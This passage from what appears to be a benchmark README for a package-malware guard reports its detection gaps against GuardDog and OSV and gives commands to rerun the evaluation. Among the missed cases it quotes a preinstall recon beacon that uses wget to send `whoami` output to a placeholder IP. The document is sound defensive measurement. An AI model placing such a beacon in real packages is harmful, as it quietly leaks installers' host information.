   - The other 13 were triggered by existing rules (agent instructions, install hook + keyword, download chain and so on).
3. **npm detection is still low.** 198 dd-npm samples were missed by the guard and caught only by GuardDog. The shape of the missed code was not examined (not verified: likely known limits of the JavaScript analyzer `js.py`, such as webpack bundle module tables, require across files, and `this.x` state).
4. **A Telegram notification tool that sends its own token to the Telegram API is flagged as `secret_exfil` (call = block)** (development set, autorcode). This comes from the vocabulary that treats messenger addresses as suspicious destinations.

#### From the code-only run (2026-10-23)

1. **Low npm code detection (35%).** Of 80 sampled misses, 51 are runtime malicious code with no install script. The guard focuses on install-time threats and looks less at runtime code.
2. **Recon beacons in install scripts are missed.** Examples: preinstall `wget "http://IP/?user=$(whoami)..."`, or `node index.js` sending host information.
3. **Shai-Hulud (`setup_bun.js`) style compromised_lib samples are missed.**
4. **Low detection on 2022 PyPI samples (34.5%).** That year's techniques are less covered by the rules.
5. **The typosquatting popular-name list has only 30 entries,** so it catches only 21%.
6. **Wrong fixed-version suggestion for lnbits 0.12.9 (0.12.12).** The PYSEC record says fixed 0.12.12 and the GHSA record says last_affected 0.12.12, which disagree. The suggestion does not take last_affected into account.
7. **Long maximum scan time (135 s).** Caused by a few large files. In a real install it fits within the scan budget (540 s).

### How to rerun

Run from the repository root with `AEGIS_BENCH` set to the dataset folder outside the repository. GuardDog runs need a separate environment with GuardDog 3.x.

```
export AEGIS_BENCH=/path/to/bench        # outside the repository
python3 -I benchmark/build_datasets.py
python3 -I benchmark/run_eval.py osv
python3 -I benchmark/run_eval.py aegis
python3 -I benchmark/run_eval.py guarddog      # needs GuardDog 3.x
python3 -I benchmark/report.py results/summary.json
python3 -I benchmark/vuln_eval.py 60 results/vuln.json
python3 -I benchmark/names_latency_eval.py names results/names.json
python3 -I benchmark/names_latency_eval.py latency results/latency.json   # run alone, with nothing else running

# behavior check, development set -> aegis-behavior.jsonl
python3 -I benchmark/run_eval.py aegis --tag behavior
python3 -I benchmark/report.py --aegis aegis-behavior --compare aegis

# evaluation set (run once)
python3 -I benchmark/build_datasets.py mal --suffix eval --seed 20261024 --exclude manifest-mal.json manifest-benign.json
python3 -I benchmark/build_datasets.py benign --suffix eval --seed 20261024 --exclude manifest-mal.json manifest-benign.json --top-ranks 1001-5000
python3 -I benchmark/run_eval.py aegis --tag behavior --manifests eval
python3 -I benchmark/run_eval.py osv --manifests eval
python3 -I benchmark/run_eval.py guarddog --manifests eval
python3 -I benchmark/report.py --aegis aegis-behavior-eval --suffix eval
```

The lists of samples looked at during rule tuning (excluded from the sets above) and the popular npm name list are not distributed. `build_datasets.py` reads them from `$AEGIS_BENCH/seen/` and `$AEGIS_BENCH/npm_names.txt` when present and skips them otherwise, so a rerun without them draws slightly different samples.

Results are written under `results/` in the `AEGIS_BENCH` folder (for example `aegis-behavior-eval.jsonl`, `guarddog-eval.jsonl`, `osv-eval.jsonl`).
